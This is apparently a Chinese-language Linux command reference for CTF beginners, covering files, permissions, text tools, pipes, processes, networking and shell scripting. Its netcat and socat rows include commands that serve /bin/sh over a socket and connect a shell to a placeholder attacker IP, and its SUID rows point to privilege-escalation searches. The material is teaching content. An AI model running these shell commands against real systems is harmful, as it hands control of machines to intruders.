---
title: Linux 基本指令
date: 2026-12-17
draft: false
description: 文件、权限、文本处理、管道、进程、网络与 Shell 脚本的常用命令。
categories:
  - Linux
tags:
  - 命令行
  - Shell
  - CTF基础
series: []
---

## 文件与目录：

| 命令      | 全称                      | 功能              | 示例                                                                                                                                                                                                                                                                                  |
| ------- | ----------------------- | --------------- | ----------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------- |
| `ls`    | List                    | 列出目录下的文件和子目录信息  | `ls 路径`（仅显示文件名）；`ls -l 路径`（显示详细属性）；`ls -a 路径`（显示隐藏文件在内的所有文件）；`ls -la 路径`（最常用组合，第一列首字符：`-` 普通文件、`d` 目录、`l` 符号链接且后跟 `链接名 -> 目标`、`b/c` 块/字符设备）                                                                                                                                         |
| `cd`    | Change Directory        | 切换工作目录          | `cd 路径`；`cd ~` 或 `cd`（用户主目录）；`cd /`（根目录）；`cd ..`（上一级目录）；`cd -`（上一次目录）                                                                                                                                                                                                               |
| `cp`    | Copy                    | 复制文件或目录         | `cp 文件1 文件2`；`cp -r 目录路径`（目录必须加 -r）                                                                                                                                                                                                                                                 |
| `mv`    | Move                    | 移动或重命名          | `mv 旧文件名 新文件名`（同目录下移动即为重命名）；`mv 文件名 目录路径`（移动到新路径下）                                                                                                                                                                                                                                  |
| `rm`    | Remove                  | 删除文件或目录         | `rm 文件名`；`rm -r 目录路径`（递归删除目录及其内容）；`rm -rf 目录路径`（强制递归删除）                                                                                                                                                                                                                             |
| `mkdir` | Make Directory          | 创建新目录           | `mkdir 目录名`（单层目录）；`mkdir -p 目录路径`（多层目录）                                                                                                                                                                                                                                             |
| `pwd`   | Print Working Directory | 显示当前位置的绝对路径     | `pwd`                                                                                                                                                                                                                                                                               |
| `find`  | Find                    | 按名字/类型/权限/时间查找  | `find . -name "*.conf"`（按名字，通配符需加引号防止 shell 先展开）；`find 路径 -type f/d/l`（f 普通文件、d 目录、l 符号链接）；`find 路径 -perm 755`（精确权限）；`find 路径 -perm -u=s -type f 2>/dev/null`（查找 SUID 文件，CTF 提权常用）；`find 路径 -mtime/atime/ctime -7/+7`（- 指 7 天以内，+ 指 7 天以前；mtime 内容修改、atime 访问、ctime 状态改变即 inode 变更） |
| `stat`  | Stat                    | 显示文件/inode 详细信息 | `stat 文件名`（大小、权限、inode 号、链接数、Access/Modify/Change 三种时间戳）                                                                                                                                                                                                                            |
| `ln`    | Link                    | 创建硬/软链接         | `ln 目标 链接名`（硬链接：指向同一 inode，不能跨文件系统、不能链接目录，删原文件后仍可读）；`ln -s 目标 链接名`（软链接：存储目标路径，类似快捷方式，目标删除后失效、可跨文件系统）                                                                                                                                                                                |
| `xxd`   | Hex Dump (vim)          | 十六进制查看/转换       | `xxd 文件名`（hex+ASCII 对照，等价常见的 `hexdump -C`）；`xxd -r < hex.txt > out.bin`（反向还原）；`xxd -s 偏移 -l 长度 文件`（只 dump 指定片段）；`echo -n A \| xxd`（字符串转 hex）                                                                                                                                        |
-  `cp/mv/rm` 注意事项：

| 命令       | 注意事项                                                                                                                                         |
| -------- | -------------------------------------------------------------------------------------------------------------------------------------------- |
| `rm -rf` | 删除不可恢复（不进回收站）；执行前务必核对路径，**绝不**对可能为空的变量直接拼接，如 `rm -rf "$dir"/` 应先用 `[ -n "$dir" ]` 判空；`rm -rf /` 是灾难性命令，现代 coreutils 有 `--preserve-root` 默认防护 |
| `mv`     | 目标同名文件会被**静默覆盖**（交互确认依赖 alias `mv -i`，脚本中不生效）；跨文件系统移动实为复制+删除，中断可能两边都有/都没有                                                                    |
| `cp -r`  | 递归复制目录必须加 `-r`（或 `-a`，保留权限/时间戳/链接属性）；复制到已存在的同名目录会放入该目录内而非覆盖                                                                                  |

## 通配符（`shell glob`，由 `shell` 在命令执行前展开，与正则不同）：

| 通配符      | 含义                           | 示例                                  |
| -------- | ---------------------------- | ----------------------------------- |
| `*`      | 匹配任意数量任意字符（含 0 个）            | `*.log` 所有以 .log 结尾；`a*c` 匹配 abc、ac |
| `?`      | 匹配恰好 1 个任意字符                 | `file?.txt` 匹配 file1.txt            |
| `[abc]`  | 匹配括号内任一字符                    | `file[0-9].txt` 匹配 file0~9          |
| `[!abc]` | 匹配不在括号内的任一字符（部分 shell 用 `^`） | `file[!0-9].txt`                    |

## 文件查看：

| 命令          | 全称                              | 功能        | 示例                                                                                                                                                   |
| ----------- | ------------------------------- | --------- | ---------------------------------------------------------------------------------------------------------------------------------------------------- |
| `cat`       | Concatenate                     | 显示文件内容    | `cat 文件名`；`cat 文件1 文件2`（依次显示多个文件）；`cat > 文件名`（创建新文件）；`cat 文件1 文件2 > 文件3`（合并多个文件）；`cat 文件1 >> 文件2`（追加内容到文件末尾）；`cat -n 文件名`（显示行号）；`cat -s 文件名`（压缩连续空行） |
| `less`      | Less                            | 分页查看文件    | `less 文件名`（空格/b 下/上翻页；`G`/`g` 跳末尾/开头；`/关键字` 搜索；`q` 退出）                                                                                         |
| `head/tail` | Head/Tail                       | 查看文件开头/末尾 | `head/tail 文件名`（显示前10行/最后10行）；`head/tail -n 行数 文件名`（显示前几行/最后几行）；`tail -f 文件名`（动态跟踪新增内容）                                                              |

## 权限与用户：

| 命令     | 全称               | 功能                          | 示例                                                                                                                                                                                                                                          |
| ------ | ---------------- | --------------------------- | ------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------- |
| `chmod` | Change Mode      | 修改权限（数字/符号/加执行）            | 数字：r=4 w=2 x=1，`chmod 755 f`（rwxr-xr-x，可执行脚本/目录穿越常用）、`chmod 644 f`（rw-r--r--，普通文件常用）；符号：`chmod u+x f`（属主加执行）、`chmod go-w f`（组和其他人去写）、`chmod a=r f`（所有人只读）；`chmod +x ./file`（等价 `a+x`，之后才能 `./file` 运行脚本；仅读权限的文件不能执行，仅有执行权限的脚本无法被 cat 读内容） |
| `chown` | Change Owner     | 修改属主/属组                     | `chown user 文件`；`chown user:group 文件`；`chown -R user:group 目录`（递归，改目录权限常需先改属主）；需要 root 权限                                                                                                                                                          |
| `sudo`  | SuperUser DO     | 以他人身份执行单条命令                 | `sudo 命令`（输入**自己**的密码，按 /etc/sudoers 授权）；`sudo -i`（模拟 root 登录 shell）；`sudo -u user 命令`；`visudo` 编辑授权文件（带语法检查）                                                                                                                                   |
| `su`    | Switch User      | 切换用户                        | `su`（切 root，需 root 密码，环境不完全切换）；`su - user`（加 `-` 加载目标用户完整登录环境）                                                                                                                                                                          |
| `umask` | User Mask        | 新建文件的默认权限屏蔽值                | `umask` 查看（常见 022）；新建**文件**基础权限 666 减去 umask（022 → 644），新建**目录**基础权限 777 减去 umask（022 → 755），注意是按位取反相与而非算术减法（如 `umask 027` 得 640 而非 639）；`umask 077` 临时修改                                                                                                                               |
| `SUID`  | Set Owner UID    | 执行时以**文件属主**身份运行            | 数字 4000，符号 `chmod u+s`；`ls -l` 显示属主执行位为 `s`；典型例子 `/usr/bin/passwd`（普通用户改 /etc/shadow）；`find / -perm -u=s 2>/dev/null` 排查提权点                                                                                                                 |
| `SGID`  | Set Group ID     | 执行时以文件属组身份运行；目录上使新建文件继承目录属组 | 数字 2000，符号 `chmod g+s`；目录 SGID 用于团队共享目录；`ls -l` 显示属组执行位为 `s`                                                                                                                                                                                 |

## 文本处理：

| 命令     | 全称                              | 功能      | 示例                                                                                                                                        |
| ------ | ------------------------------- | ------- | ----------------------------------------------------------------------------------------------------------------------------------------- |
| `grep` | Global Regular Expression Print | 搜索/过滤   | `grep -rni "flag" .`（-r 递归、-n 行号、-i 忽略大小写，三合一最常用）；`grep "关键字" 文件名`（单文件搜索）；`grep -E "a\|b"`（扩展正则，等价 egrep）；`grep -v "x"`（反向排除）；`grep -o`（只输出匹配部分）             |
| `sed`  | Stream Editor                   | 流式替换/删除 | 替换：`sed 's/old/new/' file`（每行首个）、`sed 's/old/new/g'`（全局）、`sed -i 's/old/new/g' file`（原地修改，慎用）；删除：`sed '/pattern/d'`（删匹配行）、`sed '3d'`（删第3行）；打印：`sed -n '5p'`（只输出第5行） |
| `awk`  | Aho-Weinberger-Kernighan        | 按列处理文本  | `awk '{print $1}' file`（输出第一列，$0 为整行）；`awk -F: '{print $1,$3}' /etc/passwd`（指定分隔符）；`awk 'NR==1{print}'`（按行号）；`awk '/pattern/{print $2}'`（先过滤再取列） |
| `sort` | Sort                            | 排序      | `sort file`；`sort -n`（按数值而非字典序）；`sort -r`（逆序）；`sort -u`（去重）；`sort -k2 file`（按第2列排序）                                                            |
| `uniq` | Unique                          | 相邻去重/计数 | **必须先 sort 再 uniq**：`sort file \| uniq`；`uniq -c`（每行计数，统计 TOP 常配 `sort -n -r`）；`uniq -d`（只显示重复行）                                              |
| `wc`   | Word Count                      | 统计行/词/字节 | `wc -l file`（行数）；`wc -w`（单词数）；`wc -c`（字节数）；`cat f1 f2 \| wc -l`（管道统计）                                                                          |
| `cut`  | Cut                             | 按列/字符截取 | `cut -d: -f1 /etc/passwd`（以 : 分隔取第1列）；`cut -c1-10 file`（取每行第1~10字符）；`cut -f2- file`（第2列到末尾）                                              |
| `tr`   | Translate                       | 字符转换/删除 | `tr 'a-z' 'A-Z'`（大小写转换）；`tr -d '\r'`（删 CRLF 残留，脚本跨平台常用）；`tr -s ' '`（压缩连续重复字符）；`tr ':' '\n'`（分隔符换行）                                          |
| `diff` | Difference                      | 比较文件差异 | `diff a b`；`diff -u a b`（unified 格式，即 patch 可吃的格式）；`diff -r 目录1 目录2`（递归比较目录）                                                                   |

## 基本正则（`BRE/ERE`，用于 `grep/sed`，与上面 `shell` 通配符是两套体系）：

| 符号                  | 含义                             | 示例                  |
| ------------------- | ------------------------------ | ------------------- |
| `.`                 | 任意单个字符                         | `a.c` 匹配 abc、a-c    |
| `*`                 | 前一元素重复 0 次或多次                  | `ab*c` 匹配 ac、abc、abbc |
| `^` / `$`           | 行首 / 行尾锚定                      | `^root`（行以 root 开头） |
| `[]`                | 字符集合                           | `[0-9]+`（ERE 中，一个以上数字） |
| `\+` `\?` `\|` `\(\)` | 一次以上/零或一次/或/分组（BRE 需转义；ERE 即 `grep -E` 时不用转义） | `grep -E '(ab)+c'`  |
| `\`                 | 转义元字符                          | `grep '\.'`（匹配字面点号）  |

## 管道与重定向：

| 符号           | 名称            | 功能                          | 示例                                                        |
| ------------ | ------------- | --------------------------- | --------------------------------------------------------- |
| `\|`         | 管道            | 前一命令的 stdout 作为后一命令的 stdin | `ps aux \| grep nginx`                                     |
| `>`          | 输出重定向         | stdout 写入文件，**覆盖**原有内容     | `ls > list.txt`                                           |
| `>>`         | 追加重定向         | stdout 追加到文件末尾             | `echo "new" >> log.txt`                                   |
| `2>&1`       | 错误并入标准输出      | 把 fd2 指向 fd1 当前位置          | `cmd > out.log 2>&1`（两者都进文件，顺序不能反）；bash 简写 `cmd &> out.log` |
| `&&`         | 逻辑与短路         | 前者**成功**（退出码 0）才执行后者       | `make && make install`                                    |
| `\|\|`       | 逻辑或短路         | 前者**失败**才执行后者              | `cmd \|\| echo "failed"`                                  |
| `;`          | 顺序执行          | 无条件依次执行，互不关心退出码            | `cd /tmp; ls`                                             |
| `$?`         | 退出码变量         | 上一条命令的退出状态，0 成功、非 0 失败     | `cmd; echo $?`；段错误/信号致死时为 128+信号号（如 139=SIGSEGV）          |
| `2>`         | 错误重定向         | 仅 stderr(2) 写入文件           | `find / 2> err.log`                                       |
| `<`          | 输入重定向         | 文件内容作为 stdin               | `sort < data.txt`；`cmd <<< "字符串"`（here-string）            |
| `tee`        | 分流（像 T 型管件）    | stdin 同时输出到屏幕和文件           | `cmd \| tee out.txt`；`cmd \| tee -a out.txt`（追加）             |
| `xargs`      | 参数扩展器         | 把 stdin 转成后接命令的**参数**       | `find . -name "*.log" \| xargs rm`；`xargs -n1`（每行一个参数）、`xargs -I{} cmd {}`（占位符） |

## 进程与环境：

| 命令          | 全称                  | 功能                  | 示例                                                                                                                          |
| ----------- | ------------------- | ------------------- | --------------------------------------------------------------------------------------------------------------------------- |
| `ps aux`    | Process Status      | 快照式列出进程             | `ps aux`（BSD 风格：USER/PID/%CPU/%MEM/STAT/START/TIME/COMMAND 全量进程）；`ps -ef`（System V 风格，多 PPID 列）；`ps aux \| grep xxx`（查特定进程） |
| `top`       | Top                 | 实时动态进程监控            | `top`（交互：`q` 退出、`M` 按内存排序、`k` 杀进程）；`top -p PID`（只盯一个进程）；替代：`htop`                                                           |
| `kill`      | Kill                | 发送信号终止进程            | `kill PID`（默认 SIGTERM=15，可被捕获处理）；`kill -9 PID`（SIGKILL，强制、不可捕获、最后手段）；`kill -15`、`kill -l`（列信号表）；`kill %1`（按作业号）             |
| `Ctrl+C`    | SIGINT              | 中断前台程序              | 发送 SIGINT(2)，程序可捕获；卡死不退出时用 `Ctrl+\`（SIGQUIT）或 kill -9                                                                       |
| `Ctrl+Z`    | SIGTSTP             | 挂起前台程序              | 发送 SIGTSTP(20) 暂停（非终止），`fg` 恢复、`bg` 转后台继续                                                                                   |
| `&`         | 后台符                 | 命令放入后台执行            | `sleep 100 &`（立即返回 shell，可用 jobs 查看）                                                                                        |
| `jobs`      | Jobs                | 列出当前 shell 的作业      | `jobs`（显示 `[1]` 编号与运行状态）；配合 `fg %1`（前台恢复）、`bg %1`（后台继续）                                                                     |
| `pkill`     | Process Kill        | 按名字/模式杀进程           | `pkill name`；`pkill -f "完整命令行匹配"`（连参数一起匹配）；`pkill -9 -f xxx`；对应按名启动前查找用 `pgrep -af xxx`                                     |
| `export`    | Export              | 设置/导出环境变量           | `export VAR=value`（当前 shell 及子进程可见）；`env`/`printenv`（查看全部环境变量）；`unset VAR`（删除）                                              |
| `PATH`      | Path                | 可执行文件搜索目录列表         | `echo $PATH`（冒号分隔）；`export PATH=$PATH:/new/dir`（追加，当前生效）；永久生效写入 ~/.bashrc                                                   |
| `source`    | Source              | 在当前 shell 执行脚本      | `source ./env.sh` 或 `. ./env.sh`（子 shell 执行则变量不残留，source 才生效）                                                               |
| `nohup`     | No Hangup           | 忽略挂断信号，退出终端仍运行      | `nohup cmd > out.log 2>&1 &`（标准三件套：防挂断+重定向+后台）                                                                              |
| `timeout`   | Timeout             | 限制命令运行时长            | `timeout 10 cmd`（10 秒后发 SIGTERM）；`timeout -k 3 10 cmd`（超时后再等 3 秒强杀）；`timeout 5 ./chall < payload`（CTF 防交互阻塞）                |
| `~/.bashrc` | Bash Runtime Config | bash 每次启动（非登录）执行的配置 | 写 alias、export、PS1 提示符等；改完需 `source ~/.bashrc` 重载；登录 shell 读 ~/.profile（会间接加载 bashrc）                                       |
| `alias`     | Alias               | 命令别名                | `alias ll='ls -alF'`；`alias`（列出全部）；`unalias ll`（删除）；注意脚本中默认不展开 alias，需 `shopt -s expand_aliases`                            |
| `strace`    | System Trace        | 跟踪**系统调用**和信号       | `strace ./prog`；`strace -f`（跟踪子进程）；`strace -e trace=openat,execve ./prog`（过滤类别）；`strace -p PID`（附加运行中进程）                    |
| `ltrace`    | Library Trace       | 跟踪**库函数**调用         | `ltrace ./prog`（看 gets/strcmp/system 等，CTF 逆简单题常用）；`ltrace -S`（同时显示系统调用）                                                    |

## 网络相关：

| 命令      | 全称                     | 功能           | 示例                                                                                                                            |
| ------- | ---------------------- | ------------ | ----------------------------------------------------------------------------------------------------------------------------- |
| `ssh`   | Secure Shell           | 远程登录         | `ssh user@host`（默认 22）；`ssh -p 2222 user@host`（指定端口）；`ssh -i id_rsa user@host`（key 登录）；`ssh host "命令"`（远程执行单条）                |
| `scp`   | Secure Copy            | 跨机复制（走 ssh）  | `scp file user@host:/tmp/`（上传）；`scp user@host:/tmp/file ./`（下载）；`scp -P 2222 -r 目录 user@host:/path`（大写 -P 指定端口，-r 递归）        |
| `curl`  | Client URL             | 测试接口或下载文件    | `curl 网址`（获取网页内容并打印到终端）；`curl -o 文件名 网址`（将输出保存到文件）；`curl -O 网址`（大写O，下载文件并保存为原名）                                       |
| `wget`  | World Wide Web Get     | 下载文件         | `wget 网址`（下载文件到当前目录）；`wget -O 文件名 网址`（大写O，下载并重命名）                                                                       |
| `nc`    | Netcat                 | 读写 TCP/UDP    | 监听：`nc -lvnp 4444`（l 监听、v 详细、n 不反解 DNS、p 端口）；连接：`nc host 80`；传统版可 `nc -lnvp 4444 -e /bin/sh` 反弹（openbsd 版无 -e，改用 socat/mknod）  |
| `socat` | SOcket CAT             | 双向数据中继       | 监听：`socat TCP-LISTEN:4444,reuseaddr,fork EXEC:/bin/sh`（fork 多连接，解决 nc 单连接问题）；反弹升级：``socat file:`tty`,raw,echo=0 TCP:攻击者IP:4444``（获得完整 TTY） |
| `ping`  | Packet Internet Groper | 测试网络连通性      | `ping 网址`；`ping -c 包数 网址`（发出一定数量包后自动停止）                                                                                 |
| `ip`    | IP Route 2             | 查看和管理网络接口    | `ip addr`（查看所有网卡及ip地址）；`ip route`（显示默认网关和路由表）；`ip -4 addr`（仅显示IPv4地址）                                                       |

## 常用工具：

| 命令      | 全称                        | 功能               | 示例                                                                                                                            |
| ------- | ------------------------- | ---------------- | ----------------------------------------------------------------------------------------------------------------------------- |
| `tar`   | Tape Archive              | 打包压缩             | 创建：`tar -czvf a.tar.gz 目录/`（c 建、z 过 gzip、v 显示、f 指定文件）；解压：`tar -xzvf a.tar.gz -C 目标目录/`；查看不解压：`tar -tzvf a.tar.gz`            |
| `zip`   | Zip                       | zip 压缩           | `zip -r a.zip 目录/`（-r 递归）；`unzip a.zip -d 目标目录/`；`unzip -l a.zip`（只列出内容）；`zip -e` 加密                                     |
| `apt`   | Advanced Package Tool     | Debian 系包管理      | `sudo apt update`（刷新索引）；`sudo apt install 包名`；`apt remove 包名`；`apt search 关键词`；`apt show 包名`（详情）；RHEL 系对应 `yum/dnf`       |
| `gcc`   | GNU C Compiler            | 编译 C             | `gcc -o out src.c`（指定输出名）；`gcc -m32 -no-pie -fno-stack-protector src.c`（CTF 常见：32 位、关 PIE、关栈保护）；`gcc -g`（带调试信息）          |
| `make`  | Make                      | 按 Makefile 构建   | `make`（执行第一个目标，通常 all）；`make clean`（清产物）；增量编译只重编依赖变化的文件                                                                      |
| `ldd`   | List Dynamic Dependencies | 查看动态库依赖          | `ldd ./bin`（列出依赖 so 及实际路径；"not a dynamic executable" 说明静态链接）；CTF 中用于确认 libc 版本目标                                      |
| `which` | Which                     | 查 PATH 中的可执行路径   | `which python3`；`type -a cmd`（同时显示别名/内建/路径）                                                                               |
| `man`   | Manual                    | 查看手册页            | `man 命令`（`/关键词` 搜索、`n`/`N` 跳上下匹配、`q` 退出）；`man 2 open`（第2节=系统调用，第5节=文件格式如 man 5 elf）                                      |

## `Shell` 脚本基础：

| 语法            | 说明              | 示例                                                                                                         |
| ------------- | --------------- | ---------------------------------------------------------------------------------------------------------- |
| `#!/bin/bash` | `shebang`，指定解释器 | 必须位于文件**第一行**；配合 `chmod +x script.sh` 后 `./script.sh` 执行；`bash script.sh` 方式执行则 shebang 不生效                |
| 变量            | 赋值等号两边不能有空格     | `name="hello"`；引用 `$name` 或 `${name}`（拼接时必用花括号，如 `${name}_1`）；变量默认字符串，算术用 `$((1+2))` 或 `let`               |
| 位置参数          | 脚本入参            | `$0` 脚本名；`$1`～`$9` 第1～9个参数（10 以上用 `${10}`）；`$#` 参数个数；`$@` 所有参数（各自独立，加引号 `"$@"` 遍历）；`$$` 当前进程 PID           |
| `$?`          | 上条命令退出码         | `if [ $? -eq 0 ]; then echo OK; fi`                                                                        |
| `if`          | 条件分支            | `if [ -f "$x" ]; then ...; elif [ -d "$x" ]; then ...; else ...; fi`（`[` 与内容间必须有空格）                        |
| `for`         | 遍历              | `for i in 1 2 3; do echo $i; done`；`for i in $(seq 1 10)`；`for f in *.txt; do wc -l "$f"; done`（批量文件）      |
| `while`       | 条件循环            | `while [ $i -le 10 ]; do ...; i=$((i+1)); done`；逐行读文件：`while read line; do echo "$line"; done < file`      |
| 函数            | 复用代码块           | `myfunc() { echo "$1"; return 0; }`（定义在前，调用直接写 `myfunc 参数`；函数内参数同样用 $1、$@）                                 |
| 文件测试          | `[ ]` 条件表达式     | `-f` 存在且是普通文件；`-d` 存在且是目录；`-e` 存在；`-x` 存在且可执行；`-r`/`-w` 可读/可写；`-L` 是符号链接                                   |
| 字符串/数值测试      | 同上              | 字符串：`-z "$s"` 为空、`-n "$s"` 非空、`"$a" = "$b"` 相等；数值：`-eq` 等、`-ne` 不等、`-gt`/`-ge`/`-lt`/`-le` 大于/大于等于/小于/小于等于 |

```bash
#!/bin/bash
# 示例：批量备份并报告（一行流思维 vs 脚本）
for f in /etc/*.conf; do
    if [ -r "$f" ]; then
        cp "$f" "/tmp/backup/$(basename "$f").$(date +%F)"
    fi
done
echo "done, exit=$?"
```

参考资料：
[Linux man pages online](https://man7.org/linux/man-pages/)、[Linux 命令大全 | 菜鸟教程](https://www.runoob.com/linux/linux-command-manual.html)